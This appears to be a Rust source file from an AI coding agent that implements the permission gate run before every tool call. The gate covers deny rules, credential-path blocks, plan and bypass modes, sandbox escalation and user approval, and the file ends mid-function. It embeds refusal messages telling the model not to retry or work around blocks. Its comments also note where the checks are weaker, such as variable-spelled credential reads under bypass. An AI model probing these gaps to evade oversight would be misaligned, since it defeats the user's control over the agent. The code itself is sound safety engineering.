//! permissions — the layered gate run before every tool execution, shaped
//! after claude-code's `hasPermissionsToUseToolInner` pipeline:
//!
//! deny rules → sensitive-read/write hard block → plan-mode read-only gate → bypass →
//! safety checks → ask rules → session scheduler controls → sandbox
//! auto-allow → read-only self-verdict → contained writes → allow
//! rules → session cache → ask the user.
//!
//! deny 与敏感读写硬拦截优先于所有模式，不能通过审批解除。
//! bypass 是用户显式选择的工具免审批模式：危险命令、仓库内部写入确认、ask 规则、
//! 复杂脚本与主动脱沙箱全部跳过审批。拒绝转换为 is_error tool_result，模型可改道，
//! 不会因此结束当前 turn。
//!
//! Plan mode ([`Mode::Plan`], cc's `plan` permission mode) sits below deny and
//! the sensitive-path hard blocks. Foreground Bash can use a read-only
//! sandbox. Destructive commands and explicit Bash ask rules are refused
//! outright. `exit_plan_mode` shows the plan and asks to restore the prior mode.
//!
//! Bypass mode ([`Mode::Bypass`]) 下 bash 不进 OS 沙箱（plan 285）：ssh、git、Keychain、
//! 网络照本机身份工作。前置硬限制照旧：deny 规则、明确拼出的凭据读取；字面正文点名
//! 凭据路径的调用（`Protection::Required`）仍只在沙箱里跑。选择该模式即接受执行代价：
//! 用变量绕开拼写的凭据读取不再有运行时兜底。
//!
//! 离开沙箱只由 kloop 决定（plan 283）：模型没有自己脱沙箱的参数，越界只发生在
//! 沙箱拒绝之后的升级、已记住的逐命令升级跳过沙箱内的尝试，或用户选了 bypass。
//!
//! The contained-writes layer is the file-tool counterpart of sandbox
//! auto-allow, and the reason kloop has no `acceptEdits` mode. `write_file` /
//! `edit_file` / `notebook_edit` resolve and open their target before the gate
//! runs, so a path landing inside the working directory is contained by
//! construction — the same argument that lets a sandboxed bash call skip the
//! human. Containment is a property of the call, not a trust level, so the
//! layer is unconditional instead of a mode. Manual 模式下，上方的 deny、
//! safety 与显式 ask 仍优先；`.git` 每次问，已识别的凭据或 agent state 写入硬拒绝。
//! Explicit ask rules —
//! one `ask = ["edit_file(**)"]` restores review-every-edit exactly, which is
//! why that behavior never needed a mode of its own. A write that
//! escapes the working directory is not contained and keeps asking.
//!
//! The sandbox auto-allow layer (cc's `autoAllowBashIfSandboxed`) is the
//! sandbox/approval coupling: a bash call the OS sandbox will contain needs
//! no human sign-off — containment replaces the parse-level vetting of the
//! layers below it, opaque scripts included. Everything above it still has
//! its say: deny rules, sensitive reads, safety checks, and — deliberately
//! stricter than cc — explicit ask rules ("always confirm this" is the user's
//! automation outranks it). Bypass 在这些审批层之前放行。
//! Dispatch feeds the verdict in per call.
//!
//! Bash content decisions run on the tree-sitter analysis in [`crate::shell`]:
//! a script the parser cannot fully vouch for is *opaque*：不能靠解析或 allow 规则放行，
//! 但沙箱、bypass 与逐字批准的会话记忆可放行。Native Windows PowerShell 不进 Bash
//! parser：manual 下询问或匹配 whole-tool allow，不进入会话记忆；bypass 直接放行。

use std::future::Future;
use std::path::Path;
use std::path::PathBuf;
use std::pin::Pin;
use std::sync::Arc;

use anyhow::Result;
use serde_json::Value;

#[cfg(test)]
mod approval_replay;
mod argv_roles;
mod capability;
pub(crate) use capability::CapabilityRequest;
#[cfg(all(test, unix))]
use capability::grantable_write_dir;
#[cfg(all(test, unix))]
use capability::proposed_write_dir;
pub(crate) use capability::proposed_write_dirs;
pub(crate) use capability::usable_write_grant;
pub(crate) use describe::network_programs;
mod describe;
mod facts;
pub(crate) use facts::bash_facts_are_readonly;
pub(crate) use facts::bash_protection_requirement;
pub(crate) use facts::path_is_sensitive_read;
pub use verdict::Protection;
pub use verdict::SandboxGrants;
pub use verdict::SandboxPlan;
pub use verdict::Verdict;
mod policy;
mod record;
pub use record::ApprovalAnswer;
pub use record::ApprovalDoor;
pub use record::ApprovalRecord;
pub use record::AskReason;
pub use record::MemorySource;
pub use rule::invalid_rule_reason;
mod rule;
pub(crate) mod sensitive;
#[cfg(test)]
mod testutil;
mod verdict;

use crate::shell::BashFacts;
use describe::Remember;
use describe::clip;
use describe::describe;
use describe::describe_denial;
use describe::describe_escalation;
use describe::describe_parts;
use describe::describe_plan_exit;
use describe::escalation_remember_payload;
use describe::join_notices;
use describe::remember_payload;
use describe::sub_agent_notice;
use describe::tool_title;
use describe::user_denial;
pub(crate) use describe::user_stop;
use facts::Access;
pub(crate) use facts::CallFacts;
use facts::PathFacts;
use facts::ShellFacts;
pub use policy::GlobalPermissionPolicy;
pub use policy::PermissionSession;
pub use policy::ProjectPermissionPolicy;
pub use policy::ProjectPolicyRegistry;
use policy::advance_epoch;
use rule::Rule;
use rule::parse_rules;
use rule::rules_hit;

/// The scope a human may grant to one approval request.
#[derive(Clone, Copy, Debug, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ApprovalScope {
    Once,
    WorkspaceSession,
    Project,
}

/// An approver's answer to one confirmation request.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Decision {
    Allow(ApprovalScope),
    /// Not this call; the model carries on without it. For an approver with
    /// no one behind it (headless), and for a client that asked for exactly that.
    Deny,
    /// Not this call, and stop the turn here: the user will say what to do
    /// instead. What a person's No means (plan 216).
    Stop,
}

/// Why the gate refused a call, when the difference matters to the turn.
#[derive(Clone, Debug, PartialEq, Eq)]
pub(crate) enum Refusal {
    /// A rule, a mode, or an answer that leaves the model free to go on.
    Denied(String),
    /// The person answered [`Decision::Stop`]: this call does not run, and the
    /// turn ends once its batch is done.
    Stopped,
}

fn plan_mode_refusal(name: &str) -> Refusal {
    Refusal::Denied(format!(
        "{name}: this session is in plan mode, so only read-only exploration is allowed. \
         Keep investigating, then call exit_plan_mode with your plan to get the user's approval \
         before making any changes."
    ))
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct PermissionNotice {
    pub message: String,
}

/// The supporting detail an approval carries, and what kind of thing it is.
/// Core knows which kind it just built; a frontend handed a bare string can
/// only guess, and the guesses were wrong in all three of them — a plan read as
/// a diff comes out coloured like deletions, summarised as `+0 -7`, and
/// reported over the wire as a file change (plan 194).
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum ConfirmPreview {
    /// A file change's diff: lines prefixed `+`/`-`/space by [`crate::diff`],
    /// meant to be read with those signs coloured.
    FileChange(String),
    /// A plan put up for sign-off: markdown, and long enough that it belongs in
    /// the transcript rather than a popup body.
    Plan(String),
}

impl ConfirmPreview {
    /// The text itself, for a surface that shows it without distinguishing.
    pub fn text(&self) -> &str {
        match self {
            ConfirmPreview::FileChange(text) | ConfirmPreview::Plan(text) => text,
        }
    }
}

/// One confirmation request. `approval_scopes` is authoritative: frontends
/// render only those choices and core rejects any answer outside the list.
///
/// `description` is the flat one-line form every surface can print. `title` /
/// `detail` / `notice` are the same content pulled apart for frontends that lay
/// a prompt out over several lines (the TUI's inline panel, plan 104): what kind
/// of action this is, the one thing it acts on, and why the question is being
/// asked at all. A frontend with no use for them prints `description` alone.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ConfirmRequest {
    pub description: String,
    pub title: Option<String>,
    pub detail: Option<String>,
    pub notice: Option<String>,
    pub approval_scopes: Vec<ApprovalScope>,
    pub remember_rules: Option<Vec<String>>,
    pub preview: Option<ConfirmPreview>,
    /// What a Yes gives the command beyond running, when `description` does not
    /// say it: the network or the directories a sandbox prompt is about. Unlike
    /// `notice` it leaves out this run's evidence, so two questions about the
    /// same grant compare equal here.
    pub grant: Option<SandboxGrants>,
    /// The user's own ask rule covers this call ("always confirm this"), even
    /// when the question is about a hazard, so no earlier answer may stand in
    /// for the one it wants now.
    pub always_ask: bool,
}

/// What the owning tool source says about a call (plan 303). Only MCP servers
/// supply it today: the three hints are shown on the approval card, and
/// `trusted_readonly` lets the gate's read-only self-verdict answer without a
/// question. The source never decides deny/ask/hazard/sensitive checks.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub struct SourceApproval {
    /// The server explicitly declared `readOnlyHint: true`.
    pub read_only: bool,
    /// The server explicitly declared `destructiveHint: true`.
    pub destructive: bool,
    /// The server explicitly declared `openWorldHint: true`.
    pub open_world: bool,
    /// The user opted into trusting this server's `readOnlyHint`, the tool
    /// declared it, and the server did not also declare it destructive.
    pub trusted_readonly: bool,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum EscalationApproval {
    User,
    Bypass,
    Remembered,
}

/// [`Permissions::escalate_sandbox`] 的结果，同时保留脱沙箱重试的授权来源。
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum EscalationOutcome {
    /// 已获准裸跑；结果必须标明实际授权来源。
    Approved(EscalationApproval),
    /// The user was asked and declined: keep the sandboxed failure and tell
    /// the model not to retry it.
    Declined,
    /// Declined with [`Decision::Stop`]: as `Declined`, and the turn ends.
    Stopped,
    /// Not asked (no approver, or tests/`--mock`): fall back to the
    /// model-driven denial hint.
    NotAttempted,
}

/// The escalation verdict plus the one thing only a frontend can show: a
/// project grant that ran once because the durable write failed.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Escalation {
    pub outcome: EscalationOutcome,
    pub notice: Option<PermissionNotice>,
    /// What to write into the session file about this question (plan 283);
    /// `None` when nobody would have been asked (bypass, tests).
    pub approval: Option<ApprovalRecord>,
    /// For a capability escalation, what the approval granted: the re-run
    /// stays contained, widened by these. Empty for a full escalation.
    pub grants: SandboxGrants,
}

impl Escalation {
    fn new(outcome: EscalationOutcome) -> Self {
        Self {
            outcome,
            notice: None,
            approval: None,
            grants: SandboxGrants::default(),
        }
    }

    fn granting(mut self, grants: SandboxGrants) -> Self {
        self.grants = grants;
        self
    }

    fn with_notice(outcome: EscalationOutcome, message: &str) -> Self {
        Self {
            notice: Some(PermissionNotice {
                message: message.to_string(),
            }),
            ..Self::new(outcome)
        }
    }

    fn recorded(mut self, record: ApprovalRecord) -> Self {
        self.approval = Some(record);
        self
    }
}

/// The session-cache key for "every bash command may reach the network this
/// workspace session" (plan 283). Session-only: a project remembers the
/// network per program.
const SESSION_NETWORK_SIGNATURE: &str = "sandbox_network:*";

const PROJECT_RULE_NOT_SAVED: &str =
    "project approval applied to this call only; the durable project rule was not saved";

/// The asking seam, separate from `Ui` so the streaming-output trait stays
/// synchronous. The type-erased future shape mirrors `execute_tool`: it
/// keeps the trait object-safe without an async-trait dependency.
pub trait Approver: Send + Sync {
    fn confirm(&self, req: ConfirmRequest) -> Pin<Box<dyn Future<Output = Decision> + Send + '_>>;
}

/// Gating mode, after cc's permission modes.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq)]
pub enum Mode {
    /// Ask before any call the gate cannot vouch for on its own — the mode
    /// with the most oversight, and the one in effect when no
    /// `--permission-mode` is given. cc's `default` mode, which it surfaces to
    /// the user as "Manual"; kloop uses `manual` as the one name, value and
    /// label alike. cc's second mode, `acceptEdits`, has no counterpart: its
    /// only effect was auto-approving file writes inside the working
    /// directory, which the contained-writes layer now does unconditionally,
    /// leaving nothing for a mode to hold.
    #[default]
    Manual,
    /// 跳过全部工具权限审批，保留 deny 与敏感读取硬拦截；不改变 OS 沙箱配置。
    Bypass,
    /// Read-only exploration only: every write/mutating call is refused so the
    /// agent plans first and acts only after the user approves the plan via the
    /// `exit_plan_mode` tool (cc's `plan` permission mode).
    Plan,
}

impl Mode {
    /// Short name shown in the CLI flag, the TUI status bar, and prompt text.
    pub fn label(self) -> &'static str {
        match self {
            Mode::Manual => "manual",
            Mode::Bypass => "bypass",
            Mode::Plan => "plan",
        }
    }

    /// The next mode in the shift+Tab cycle — manual ⇄ plan. Bypass is
    /// deliberately NOT reached by cycling — it is the dangerous one, opted
    /// into explicitly with `--permission-mode bypass`; stepping out of it
    /// lands on manual.
    pub fn cycled(self) -> Mode {
        match self {
            Mode::Manual => Mode::Plan,
            Mode::Plan => Mode::Manual,
            Mode::Bypass => Mode::Manual,
        }
    }
}

/// The outcome of [`Permissions::confirm_exit_plan`] — `exit_plan_mode`'s
/// approval step.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum PlanExitOutcome {
    /// Approved (or no gate): plan mode is off; the restored mode is returned.
    Approved(Mode),
    /// The user declined: the session stays in plan mode.
    Declined,
    /// Declined with [`Decision::Stop`]: still in plan mode, and the turn ends.
    Stopped,
    /// No approver available (headless / no TTY): the tool reports the block.
    NoApprover,
}

/// Raw rule strings by behavior, before parsing. Formats:
/// `tool_name` (whole tool), `bash(<tokens>)` / `bash(<tokens> *)`
/// (per-segment argv prefix), `write_file(<glob>)` / `edit_file(<glob>)` /
/// `read_file(<glob>)` (path glob, gitignore-style `**` supported).
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct PermissionRules {
    pub allow: Vec<String>,
    pub deny: Vec<String>,
    pub ask: Vec<String>,
}

/// Parsed durable allow rules. Construction always goes through the same parser
/// the runtime gate uses, so the CLI store cannot publish syntax the gate would
/// interpret differently after restart.
#[derive(Clone, Debug)]
pub struct ProjectAllowRules {
    raw: Vec<String>,
    parsed: Vec<Rule>,
}

impl ProjectAllowRules {
    pub fn parse(entries: &[String]) -> Result<Self> {
        Ok(Self {
            raw: entries.to_vec(),
            parsed: parse_rules(entries)?,
        })
    }

    pub fn empty() -> Self {
        Self {
            raw: Vec::new(),
            parsed: Vec::new(),
        }
    }

    pub fn raw(&self) -> &[String] {
        &self.raw
    }

    fn parsed(&self) -> &[Rule] {
        &self.parsed
    }
}

impl PartialEq for ProjectAllowRules {
    fn eq(&self, other: &Self) -> bool {
        self.raw == other.raw
    }
}

impl Eq for ProjectAllowRules {}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ProjectPolicySnapshot {
    pub revision: u64,
    pub allow: ProjectAllowRules,
}

impl ProjectPolicySnapshot {
    pub fn empty() -> Self {
        Self {
            revision: 0,
            allow: ProjectAllowRules::empty(),
        }
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum ProjectPolicyStoreError {
    Unavailable,
    Invalid,
    PersistenceFailed,
}

impl std::fmt::Display for ProjectPolicyStoreError {
    fn fmt(&self, formatter: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        formatter.write_str(match self {
            Self::Unavailable => "project permission storage is unavailable",
            Self::Invalid => "project permission storage is invalid",
            Self::PersistenceFailed => "project permission storage could not be updated",
        })
    }
}

impl std::error::Error for ProjectPolicyStoreError {}

pub trait ProjectPermissionWriter: Send + Sync {
    fn append_allow(
        &self,
        project_id: crate::project::ProjectId,
        additions: ProjectAllowRules,
    ) -> Pin<
        Box<
            dyn Future<Output = std::result::Result<ProjectPolicySnapshot, ProjectPolicyStoreError>>
                + Send
                + '_,
        >,
    >;
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Hash)]
pub(crate) struct PermissionCapabilityEpoch {
    project: u64,
    mode: u64,
    workspace_session: u64,
}

pub struct Permissions {
    /// Tests and `--mock` only: skip every layer including deny.
    allow_everything: bool,
    global: Arc<GlobalPermissionPolicy>,
    project: Arc<ProjectPermissionPolicy>,
    session: Arc<PermissionSession>,
    identity: crate::project::WorkspaceIdentity,
    /// Answers instead of the session's approver ([`Self::with_approver`]).
    approver: Option<Arc<dyn Approver>>,
}

impl Permissions {
    /// No gating at all — for tests and the keyless `--mock` demo, where
    /// nobody is at the keyboard. The CLI's bypass mode is not this escape.
    pub fn allow_all() -> Self {
        Self {
            allow_everything: true,
            global: Arc::new(GlobalPermissionPolicy::empty()),
            project: Arc::new(ProjectPermissionPolicy::unavailable()),
            session: Arc::new(PermissionSession::new(Mode::Bypass, None)),
            identity: crate::project::WorkspaceIdentity::ephemeral(PathBuf::from("/")),
            approver: None,
        }
    }

    /// Compatibility constructor for focused gates and test fixtures. `allow`
    /// entries seed the project layer, never the global layer.
    pub fn new(
        mode: Mode,
        rules: &PermissionRules,
        cwd: PathBuf,
        approver: Option<Arc<dyn Approver>>,
    ) -> Result<Self> {
        let identity = crate::project::WorkspaceIdentity::resolve(&cwd);
        let project = match identity.project_id().cloned() {
            Some(project_id) => ProjectPermissionPolicy::available(
                project_id,
                ProjectPolicySnapshot {
                    revision: 0,
                    allow: ProjectAllowRules::parse(&rules.allow)?,
                },
                None,
            ),
            None => ProjectPermissionPolicy::unavailable(),
        };
        Ok(Self {
            allow_everything: false,
            global: Arc::new(GlobalPermissionPolicy::new(&rules.deny, &rules.ask)?),
            project: Arc::new(project),
            session: Arc::new(PermissionSession::new(mode, approver)),
            identity,
            approver: None,
        })
    }

    pub fn from_layers(
        global: Arc<GlobalPermissionPolicy>,
        project: Arc<ProjectPermissionPolicy>,
        session: Arc<PermissionSession>,
        identity: crate::project::WorkspaceIdentity,
    ) -> Self {
        Self {
            allow_everything: false,
            global,
            project,
            session,
            identity,
            approver: None,
        }
    }

    pub fn identity(&self) -> &crate::project::WorkspaceIdentity {
        &self.identity
    }

    /// The gate a fresh session (`/clear`, rewind) starts with. The global and
    /// project layers and the approver carry over; the session layer does not:
    /// nothing it remembered is still granted. The mode is the user's way of
    /// working and stays — except plan mode, which was entered for the old
    /// conversation's task and falls back to the mode it was entered from.
    pub fn fresh_session(&self) -> Self {
        let mode = {
            let state = self.session.mode.lock().unwrap();
            match state.current {
                Mode::Plan => state.pre_plan,
                current => current,
            }
        };
        Self {
            allow_everything: self.allow_everything,
            global: Arc::clone(&self.global),
            project: Arc::clone(&self.project),
            session: Arc::new(PermissionSession::new(mode, self.session.approver.clone())),
            identity: self.identity.clone(),
            approver: None,
        }
    }

    pub(crate) fn capability_epoch(&self) -> PermissionCapabilityEpoch {
        let project = self.project.capability_epoch();
        let mode = self.session.mode.lock().unwrap().capability_epoch;
        let workspace_session = self
            .session
            .cache
            .lock()
            .unwrap()
            .get(self.identity.workspace_id())
            .map_or(0, |cache| cache.capability_epoch);
        PermissionCapabilityEpoch {
            project,
            mode,
            workspace_session,
        }
    }

    /// This gate with its questions going through `wrap(the session's approver)`.
    /// Mode, rules and remembered answers stay shared with the session. A gate
    /// that has nobody to ask still has nobody.
    pub(crate) fn with_approver(
        &self,
        wrap: impl FnOnce(Arc<dyn Approver>) -> Arc<dyn Approver>,
    ) -> Self {
        Self {
            approver: self.approver().cloned().map(wrap),
            ..self.for_workspace(self.identity.clone())
        }
    }

    fn approver(&self) -> Option<&Arc<dyn Approver>> {
        self.approver.as_ref().or(self.session.approver.as_ref())
    }

    pub fn for_workspace(&self, identity: crate::project::WorkspaceIdentity) -> Self {
        Self {
            allow_everything: self.allow_everything,
            global: Arc::clone(&self.global),
            project: Arc::clone(&self.project),
            session: Arc::clone(&self.session),
            identity,
            approver: self.approver.clone(),
        }
    }

    /// The gating mode in effect right now.
    pub fn mode(&self) -> Mode {
        self.session.mode.lock().unwrap().current
    }

    /// Change the gating mode at runtime (the TUI's shift+Tab cycle). Entering
    /// plan mode from a non-plan mode records what to restore on a later
    /// `exit_plan_mode` approval.
    pub fn set_mode(&self, mode: Mode) {
        let mut state = self.session.mode.lock().unwrap();
        if state.current == mode {
            return;
        }
        if mode == Mode::Plan {
            state.pre_plan = state.current;
        }
        state.current = mode;
        advance_epoch(&mut state.capability_epoch, "permission mode");
    }

    /// Enter plan mode as one session transition. Returns true only when the
    /// mode changed; repeated EnterPlanMode calls are idempotent and preserve
    /// the original pre-plan mode.
    pub fn enter_plan(&self) -> bool {
        let mut state = self.session.mode.lock().unwrap();
        if state.current == Mode::Plan {
            return false;
        }
        state.pre_plan = state.current;
        state.current = Mode::Plan;
        advance_epoch(&mut state.capability_epoch, "permission mode");
        true
    }

    /// Leave plan mode, restoring the mode active when it was entered (manual
    /// if none was recorded); returns the restored mode.
    fn exit_plan(&self) -> Mode {
        let mut state = self.session.mode.lock().unwrap();
        let restore = state.pre_plan;
        if state.current == restore {
            return restore;
        }
        state.current = restore;
        advance_epoch(&mut state.capability_epoch, "permission mode");
        restore
    }

    /// `exit_plan_mode`'s approval step: present the plan for sign-off. On
    /// approval, leave plan mode (restoring the pre-plan mode) and return it; on
    /// denial, stay in plan mode. Like [`Permissions::escalate_sandbox`], this
    /// does not re-litigate the call — it only shows the plan and flips the mode.
    pub async fn confirm_exit_plan(&self, plan: &str, depth: u8) -> PlanExitOutcome {
        // Tests / `--mock`: no gate at all, so honor the exit without a prompt.
        if self.allow_everything {
            return PlanExitOutcome::Approved(self.exit_plan());
        }
        let Some(approver) = self.approver() else {
            return PlanExitOutcome::NoApprover;
        };
        let req = ConfirmRequest {
            description: describe_plan_exit(depth),
            title: Some("Exit plan mode".to_string()),
            detail: None,
            notice: sub_agent_notice(depth),
            approval_scopes: vec![ApprovalScope::Once],
            remember_rules: None,
            preview: Some(ConfirmPreview::Plan(plan.to_string())),
            grant: None,
            always_ask: false,
        };
        match approver.confirm(req).await {
            Decision::Allow(ApprovalScope::Once) => PlanExitOutcome::Approved(self.exit_plan()),
            Decision::Allow(ApprovalScope::WorkspaceSession | ApprovalScope::Project)
            | Decision::Deny => PlanExitOutcome::Declined,
            Decision::Stop => PlanExitOutcome::Stopped,
        }
    }

    /// Whether this tool call may run. A successful result may carry a safe,
    /// user-visible notice (for example, a project grant that ran once because
    /// durable persistence failed).
    /// This form assumes an unknown shell flavor and leaves auto-allow disabled.
    /// Dispatch passes its execution context to the gate directly.
    pub async fn check(&self, name: &str, input: &Value, depth: u8) -> Result<Verdict, String> {
        self.check_call(name, input, depth, /*sandbox_auto_allow*/ false)
            .await
    }

    /// `sandbox_auto_allow`: this call will execute inside an OS sandbox
    /// whose policy opts into approval-free contained runs. Only dispatch
    /// can know that (it is a fact of the call, not of the gate), so it
    /// arrives as a parameter.
    ///
    /// This form assumes an unknown shell flavor and reports [`Decision::Stop`]
    /// as a denial. Runtime dispatch, injections and scheduled checks pass the
    /// selected flavor through the execution context.
    pub async fn check_call(
        &self,
        name: &str,
        input: &Value,
        depth: u8,
        sandbox_auto_allow: bool,
    ) -> Result<Verdict, String> {
        self.check_call_with_resolved_path(
            name,
            input,
            None,
            None,
            depth,
            crate::sandbox::ExecutionContext::approval_only(sandbox_auto_allow),
            None,
        )
        .await
        .map_err(|refusal| match refusal {
            Refusal::Denied(reason) => reason,
            Refusal::Stopped => user_denial(name),
        })
    }

    pub(crate) async fn check_call_with_execution(
        &self,
        name: &str,
        input: &Value,
        depth: u8,
        execution: crate::sandbox::ExecutionContext<'_>,
        facts: Option<&BashFacts>,
    ) -> Result<Verdict, String> {
        self.check_call_with_resolved_path(name, input, None, None, depth, execution, facts)
            .await
            .map_err(|refusal| match refusal {
                Refusal::Denied(reason) => reason,
                Refusal::Stopped => user_denial(name),
            })
    }

    /// Mutation dispatch resolves and opens the target parent before permission.
    /// Supplying that effective path keeps safety/containment on the frozen
    /// target while path rules still see the model's original alias spelling.
    #[allow(clippy::too_many_arguments)]
    pub(crate) async fn check_call_with_resolved_path(
        &self,
        name: &str,
        input: &Value,
        resolved_path: Option<&Path>,
        preview_context: Option<&crate::diff::MutationPreviewContext>,
        depth: u8,
        execution: crate::sandbox::ExecutionContext<'_>,
        facts: Option<&BashFacts>,
    ) -> Result<Verdict, Refusal> {
        self.gate_call(
            name,
            input,
            resolved_path,
            preview_context,
            depth,
            execution,
            facts,
        )
        .await
        .result
    }

    /// [`Self::check_call_with_resolved_path`] plus what to record about the
    /// question, for a caller that writes to a session file.
    #[allow(clippy::too_many_arguments)]
    pub(crate) async fn gate_call(
        &self,
        name: &str,
        input: &Value,
        resolved_path: Option<&Path>,
        preview_context: Option<&crate::diff::MutationPreviewContext>,
        depth: u8,
        execution: crate::sandbox::ExecutionContext<'_>,
        facts: Option<&BashFacts>,
    ) -> GateOutcome {
        self.gate_call_with_source(
            name,
            input,
            resolved_path,
            preview_context,
            depth,
            execution,
            facts,
            None,
        )
        .await
    }

    /// [`Self::gate_call`] with the owning source's advisory metadata. MCP
    /// dispatch passes what the server declared; every other caller has none.
    #[allow(clippy::too_many_arguments)]
    pub(crate) async fn gate_call_with_source(
        &self,
        name: &str,
        input: &Value,
        resolved_path: Option<&Path>,
        preview_context: Option<&crate::diff::MutationPreviewContext>,
        depth: u8,
        execution: crate::sandbox::ExecutionContext<'_>,
        facts: Option<&BashFacts>,
        source: Option<SourceApproval>,
    ) -> GateOutcome {
        let mut approval = None;
        let result = self
            .decide(
                name,
                input,
                resolved_path,
                preview_context,
                depth,
                execution,
                facts,
                source,
                &mut approval,
            )
            .await;
        let mut approvals: Vec<ApprovalRecord> = approval.into_iter().collect();
        // Only a call that will actually run uncontained spared a question.
        if let Ok(verdict) = &result
            && verdict.sandbox == SandboxPlan::Escalated
            && let Some(record) = self.escalated_before_run(input, facts)
        {
            approvals.push(record);
        }
        GateOutcome { result, approvals }
    }

    /// The record for a call a remembered escalation takes out of the sandbox
    /// before it runs. Neither the gate (which auto-allows it at the sandbox
    /// layer) nor the executor (which skips the contained attempt) asks
    /// anything, so without this a memory that keeps working is invisible.
    fn escalated_before_run(
        &self,
        input: &Value,
        facts: Option<&BashFacts>,
    ) -> Option<ApprovalRecord> {
        let command = input["command"].as_str()?;
        let remember = escalation_remember_payload(command, self.identity.cwd(), facts)?;
        let by = self.escalation_memory_source(&remember)?;
        Some(ApprovalRecord {
            door: ApprovalDoor::Escalation,
            tool: "bash".to_string(),
            reason: AskReason::EscalatedBeforeRun,
            detail: clip(command),
            keys: remember.signatures,
            rules: remember.rules,
            offered: Vec::new(),
            answer: ApprovalAnswer::Remembered { by },
        })
    }

    #[allow(clippy::too_many_arguments)]
    async fn decide(
        &self,
        name: &str,
        input: &Value,
        resolved_path: Option<&Path>,
        preview_context: Option<&crate::diff::MutationPreviewContext>,
        depth: u8,
        execution: crate::sandbox::ExecutionContext<'_>,
        facts: Option<&BashFacts>,
        source: Option<SourceApproval>,
        approval: &mut Option<ApprovalRecord>,
    ) -> Result<Verdict, Refusal> {
        if self.allow_everything {
            return Ok(Verdict {
                sandbox: if execution.policy().is_some() {
                    SandboxPlan::Contained
                } else {
                    SandboxPlan::None
                },
                ..Verdict::default()
            });
        }
        let mut call = CallFacts::gather_with_execution(
            name,
            input,
            self.identity.cwd(),
            resolved_path,
            execution,
            facts,
        );
        call.trusted_readonly =
            source.is_some_and(|source| source.trusted_readonly && !source.destructive);
        let resolved_input = call
            .path
            .as_ref()
            .zip(call.path_key)
            .map(|(path, path_key)| {
                let mut resolved = input.clone();
                resolved[path_key] = Value::String(path.normalized.to_string_lossy().into_owned());
                resolved
            });
        let approval_input = resolved_input.as_ref().unwrap_or(input);
        // 1. Deny rules — before everything, immune to every mode.
        if self.matches_deny(name, &call) {
            return Err(Refusal::Denied(format!(
                "{name}: blocked by a deny permission rule. Do not retry this call or try to \
                 work around the rule; choose a different approach or ask the user."
            )));
        }

        // 2. Sensitive reads — credentials and agent state must never enter the
        // model context. This is a hard verdict before plan/sandbox/bypass and
        // cannot be remembered or approved away.
        if call.sensitive_read {
            return Err(Refusal::Denied(format!(
                "{name}: reading this sensitive path is blocked. Do not retry or work around the protection."
            )));
        }

        if call.sensitive_write {
            // 敏感写入或无法排除敏感落点的明确写目标，不能用审批或 bypass 覆盖。
            return Err(Refusal::Denied(format!(
                "{name}: writing this sensitive path is blocked. Do not retry or work around the protection."
            )));
        }

        // 3. Plan Bash must settle before either approval or capability memory.
        if self.mode() == Mode::Plan {
            if name == "bash" {
                if !call.shell_facts_complete
                    || call.bash_has_write_redirect
                    || input["background"].as_bool() == Some(true)
                    || call.hazard(name).is_some()
                    || self.matches_ask(name, &call)
                {
                    return Err(plan_mode_refusal(name));
                }
                if execution.policy().is_some() {
                    if crate::sandbox::seatbelt_applicable() {
                        return Ok(Verdict {
                            sandbox: SandboxPlan::PlanReadOnly,
                            ..Verdict::default()
                        });
                    }
                    // 工作区已要求沙箱但无法应用（嵌套沙箱、探针失败）时直接拒绝，
                    // 不把 `git status` 等可能触发仓库配置或刷新索引的命令静默降级为无隔离。
                    return Err(Refusal::Denied(
                        crate::sandbox::PLAN_SANDBOX_UNAVAILABLE.into(),
                    ));
                }
                if !call.is_readonly_without_source_claims(name) {
                    return Err(Refusal::Denied(
                        crate::sandbox::PLAN_SANDBOX_UNAVAILABLE.into(),
                    ));
                }
                let sandbox = if execution.auto_allow {
                    // 沙箱盲入口可在静态只读判决中保留调用方声明的隔离方式。
                    SandboxPlan::Contained
                } else {
                    SandboxPlan::None
                };
                return Ok(Verdict {
                    sandbox,
                    ..Verdict::default()
                });
            }
            if !call.is_readonly_without_source_claims(name) {
                return Err(plan_mode_refusal(name));
            }
        }

        let (sandbox, protection) = self.execution_plan(input, &call, execution, facts);
        let grants = if sandbox == SandboxPlan::Contained && execution.policy().is_some() {
            self.sandbox_grants(&call)
        } else {
            SandboxGrants::default()
        };
        let allow = |notice| Verdict {
            sandbox,
            protection,
            notice,
            grants: grants.clone(),
        };
        // 需要实际沙箱保护的字面正文（heredoc 里的凭据探针）不能被审批或
        // 已记住的升级带出沙箱；bypass 也不算。第 2 层已经拦了直接读取，
        // 这里只剩“沙箱本身是保护”的那一类。
        if protection == Protection::Required && sandbox != SandboxPlan::Contained {
            return Err(Refusal::Denied(crate::sandbox::PROTECTION_REQUIRED.into()));
        }

        // 4. Bypass — 用户显式选择工具免审批，前面的硬限制仍优先。bypass 也不进沙箱
        // （plan 285）：沙箱拒绝后本来就免审批脱沙箱重跑，留在沙箱里只剩运行时挡凭据
        // 读取，换来的是 ssh/Keychain 用不了、拒绝认不出时说不清的失败和重跑两遍。
        // 正文凭据探针（`Protection::Required`）仍只在沙箱里跑。
        if self.mode() == Mode::Bypass {
            if sandbox == SandboxPlan::Contained && protection != Protection::Required {
                return Ok(Verdict {
                    sandbox: SandboxPlan::None,
                    protection,
                    notice: None,
                    grants: SandboxGrants::default(),
                });
            }
            return Ok(allow(None));
        }

        // 5. Safety checks — manual 下直接询问用户。
        if let Some(hazard) = call.hazard(name) {
            let reason = AskReason::Hazard {
                tag: hazard.tag.to_string(),
            };
            return self
